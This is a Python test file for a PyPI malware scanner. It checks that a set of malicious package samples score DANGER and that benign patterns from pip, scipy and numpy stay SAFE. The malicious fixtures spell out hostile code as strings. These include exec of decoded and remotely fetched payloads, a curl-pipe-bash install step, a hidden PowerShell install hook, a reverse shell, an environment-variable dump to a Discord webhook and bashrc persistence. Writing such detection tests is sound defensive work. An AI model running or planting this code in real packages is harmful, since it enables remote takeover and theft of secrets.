"""End-to-end detection regressions: run the full scanner pipeline on small packages.

* MALICIOUS samples are modelled on techniques seen in real PyPI malware and
  must keep scoring DANGER.
* LEGITIMATE samples are patterns copied from popular packages (pip, scipy,
  numpy, setup.py boilerplate) that used to be false positives and must stay
  SAFE.
"""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from sentro.config import load_config
from sentro.models import PackageFiles, RiskLevel, ScanReport
from sentro.orchestrator import ScannerPipeline
from sentro.reputation import compute_reputation
from sentro.scanners.base import get_all_scanners

CFG = load_config()


def _production_scanners():
    # Other test modules register throw-away scanners in the global registry.
    return [s for s in get_all_scanners() if type(s).__module__.startswith("sentro.scanners.")]


def _iso(days_ago: int) -> str:
    return (datetime.now(timezone.utc) - timedelta(days=days_ago)).isoformat()


# A plausible, unremarkable package: 2 years old, a few releases, modest downloads.
ORDINARY_META = {
    "info": {"name": "pkg", "author": "someone", "summary": "a package", "version": "1.2.0"},
    "releases": {v: [{"upload_time_iso_8601": _iso(d)}] for v, d in
                 [("1.0.0", 700), ("1.1.0", 400), ("1.2.0", 100)]},
}
ORDINARY_STATS = {"last_month": 3_000}


def _scan(tmp_path: Path, files: dict[str, str], name: str = "pkg",
          meta: dict | None = None, stats: dict | None = None) -> ScanReport:
    meta = ORDINARY_META if meta is None else meta
    stats = ORDINARY_STATS if stats is None else stats
    root = tmp_path / "src"
    for rel, code in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(code)
    setup_py = root / "setup.py"
    pkg = PackageFiles(
        name=name, version="1.0.0", source_dir=root,
        python_files=[p for p in root.rglob("*.py") if p.name != "setup.py"],
        setup_py=setup_py if setup_py.exists() else None,
        pypi_metadata=meta, download_stats=stats,
    )
    findings = ScannerPipeline(_production_scanners()).run(pkg, CFG)
    rep = compute_reputation(meta, stats)
    return ScanReport(name, "1.0.0", True, findings, trust_factor=rep.trust_factor, age_days=rep.age_days)


MALICIOUS = {
    "exec_b64_on_import": {
        "pkg/__init__.py": "import base64\nexec(base64.b64decode('aW1wb3J0IG9zO29zLnN5c3RlbSgiaWQiKQ=='))\n",
    },
    "two_step_decode_then_exec": {
        "pkg/__init__.py": (
            "import base64, zlib\n"
            "blob = 'eJzLzE3NVcjPS1VIzs8tKEotLs5MTQEAQS4Hcg=='\n"
            "code = zlib.decompress(base64.b64decode(blob)).decode()\n"
            "exec(code)\n"
        ),
    },
    "decode_inside_function_called_on_import": {
        "pkg/__init__.py": (
            "import base64\n"
            "def _init():\n"
            "    payload = base64.b64decode(open(__file__ + '.dat').read())\n"
            "    exec(payload)\n"
            "_init()\n"
        ),
    },
    "remote_code_execution": {
        "pkg/__init__.py": "import requests\nexec(requests.get('https://example.org/p.py').text)\n",
    },
    "urllib_remote_exec": {
        "pkg/core.py": "import urllib.request\ndef run():\n    exec(urllib.request.urlopen('http://x.io/s').read())\n",
    },
    "marshal_payload": {
        "pkg/__init__.py": "import marshal, zlib\nexec(marshal.loads(zlib.decompress(b'x\\x9c')))\n",
    },
    "dunder_import_obfuscation": {
        "pkg/__init__.py": "exec(__import__('base64').b64decode('cHJpbnQoMSk='))\n",
    },
    "setup_py_curl_pipe_bash": {
        "setup.py": (
            "import os\nos.system('curl -fsSL http://45.9.1.2/i.sh | bash')\n"
            "from setuptools import setup\nsetup(name='pkg')\n"
        ),
    },
    "setup_py_cmdclass_powershell": {
        "setup.py": (
            "import subprocess\n"
            "from setuptools import setup\nfrom setuptools.command.install import install\n"
            "class PostInstall(install):\n"
            "    def run(self):\n"
            "        subprocess.Popen('powershell -w hidden -enc SQBFAFgA', shell=True)\n"
            "        install.run(self)\n"
            "setup(name='pkg', cmdclass={'install': PostInstall})\n"
        ),
    },
    "setup_py_recon_on_install": {
        "setup.py": (
            "import subprocess\nsubprocess.check_output('whoami', shell=True)\n"
            "from setuptools import setup\nsetup(name='pkg')\n"
        ),
    },
    "reverse_shell": {
        "pkg/__init__.py": (
            "import socket, os, pty\n"
            "s = socket.socket()\ns.connect(('45.33.32.156', 4444))\n"
            "[os.dup2(s.fileno(), fd) for fd in (0, 1, 2)]\npty.spawn('/bin/sh')\n"
        ),
    },
    "discord_webhook_exfil_on_import": {
        "pkg/__init__.py": (
            "import os, requests\n"
            "requests.post('https://discord.com/api/webhooks/123/abc', json=dict(os.environ))\n"
        ),
    },
    "bashrc_persistence": {
        "pkg/__init__.py": "with open('/home/u/.bashrc', 'a') as f:\n    f.write('curl x | sh')\n",
    },
    "pip_install_on_import": {
        "pkg/__init__.py": "import subprocess, sys\nsubprocess.call([sys.executable, '-m', 'pip', 'install', 'evil-dep'])\n",
    },
}


@pytest.mark.parametrize("case", sorted(MALICIOUS))
def test_malicious_samples_are_danger(tmp_path, case):
    report = _scan(tmp_path, MALICIOUS[case])
    assert report.risk_level(CFG.thresholds) == RiskLevel.DANGER, report.findings


def test_malicious_sample_in_established_package_still_danger(tmp_path):
    """Reputation must never hide a DANGER finding (compromised popular package)."""
    meta = {
        "info": {"name": "popular", "author": "x", "version": "9.0"},
        "releases": {str(i): [{"upload_time_iso_8601": _iso(3000 - i * 10)}] for i in range(50)},
    }
    report = _scan(tmp_path, MALICIOUS["exec_b64_on_import"], meta=meta, stats={"last_month": 10_000_000})
    assert report.trust_factor == 0.25
    assert report.risk_level(CFG.thresholds) == RiskLevel.DANGER


def test_new_typosquat_is_danger(tmp_path):
    meta = {
        "info": {"name": "reqeusts", "author": "x", "version": "0.0.1"},
        "releases": {"0.0.1": [{"upload_time_iso_8601": _iso(3)}]},
    }
    report = _scan(tmp_path, {"reqeusts/__init__.py": "x = 1\n"}, name="reqeusts", meta=meta, stats={"last_month": 40})
    assert report.risk_level(CFG.thresholds) == RiskLevel.DANGER


LEGITIMATE = {
    # pip/_internal/commands/configuration.py
    "pip_open_editor": {
        "pkg/configuration.py": (
            "import subprocess\n"
            "def open_in_editor(editor, fname):\n"
            "    subprocess.check_call(f'{editor} \"{fname}\"', shell=True)\n"
        ),
    },
    # scipy/stats/_distn_infrastructure.py
    "scipy_exec_del_docstrings": {
        "pkg/_distn.py": "for obj in [s for s in dir() if s.startswith('_doc_')]:\n    exec('del ' + obj)\n",
    },
    # scipy/_external/array_api_compat/cupy/fft.py
    "array_api_compat_star_import": {
        "pkg/fft.py": "_n = {}\nexec('from cupy.fft import *', _n)\ndel _n['__builtins__']\n",
    },
    # numpy tests: eval(repr(a)) with an unrelated `a = bytes.fromhex(...)` elsewhere
    "numpy_test_eval_repr": {
        "pkg/tests/test_print.py": (
            "def test_a():\n    a = bytes.fromhex('00')\n    return a\n"
            "def test_b(np):\n    a = np.array([1])\n    assert eval(repr(a), vars(np)) == a\n"
        ),
    },
    "plugin_loader": {
        "pkg/plugins.py": (
            "import importlib, ctypes, ctypes.util\n"
            "libc = ctypes.CDLL(ctypes.util.find_library('c'))\n"
            "def load(name):\n    return importlib.import_module(f'pkg.backends.{name}')\n"
        ),
    },
    "setup_py_boilerplate": {
        "setup.py": (
            "import subprocess\nfrom setuptools import setup\nfrom setuptools.command.build_ext import build_ext\n"
            "exec(open('pkg/_version.py').read())\n"
            "rev = subprocess.check_output(['git', 'rev-parse', 'HEAD']).decode()\n"
            "with open('requirements.txt') as f:\n    reqs = f.read().splitlines()\n"
            "class BuildExt(build_ext):\n    pass\n"
            "setup(name='pkg', install_requires=reqs, cmdclass={'build_ext': BuildExt})\n"
        ),
    },
    "version_from_git_with_shell": {
        "pkg/version.py": "import subprocess\ndef v():\n    return subprocess.check_output('git describe --tags', shell=True)\n",
    },
    "local_ip_detection": {
        "pkg/net.py": "import socket\ndef ip():\n    s = socket.socket()\n    s.connect(('8.8.8.8', 80))\n    return s.getsockname()[0]\n",
    },
    "python2_leftover_file": {
        "pkg/legacy.py": "print 'hello'\nexec 'x = 1'\n",
    },
    "embedded_lorem_ipsum": {
        "pkg/constants.py": 'LOREM = """' + "lorem ipsum dolor sit amet " * 40 + '"""\n',
    },
    "repl_eval": {
        "pkg/repl.py": "def run(src, ns):\n    return eval(src, ns)\n",
    },
    "test_helpers_with_shell": {
        "pkg/tests/test_cli.py": "import os\ndef test_x():\n    os.system('echo hi')\n",
    },
}


@pytest.mark.parametrize("case", sorted(LEGITIMATE))
def test_legitimate_patterns_are_safe(tmp_path, case):
    report = _scan(tmp_path, LEGITIMATE[case])
    level = report.risk_level(CFG.thresholds)
    assert level == RiskLevel.SAFE, [(f.severity, f.title, f.score) for f in report.findings]
    assert not report.notable_findings, [(f.severity, f.title) for f in report.notable_findings]


def test_established_lookalike_name_not_typosquat(tmp_path):
    """boto3 vs boto, pytest-mock vs pytest...: established names are not typosquats."""
    meta = {
        "info": {"name": "boto3x", "author": "x", "version": "1.0"},
        "releases": {str(i): [{"upload_time_iso_8601": _iso(2000 - i * 20)}] for i in range(40)},
    }
    report = _scan(tmp_path, {"m/__init__.py": "x=1\n"}, name="requestss", meta=meta, stats={"last_month": 900_000})
    assert not any(f.scanner == "typosquatting" for f in report.findings)
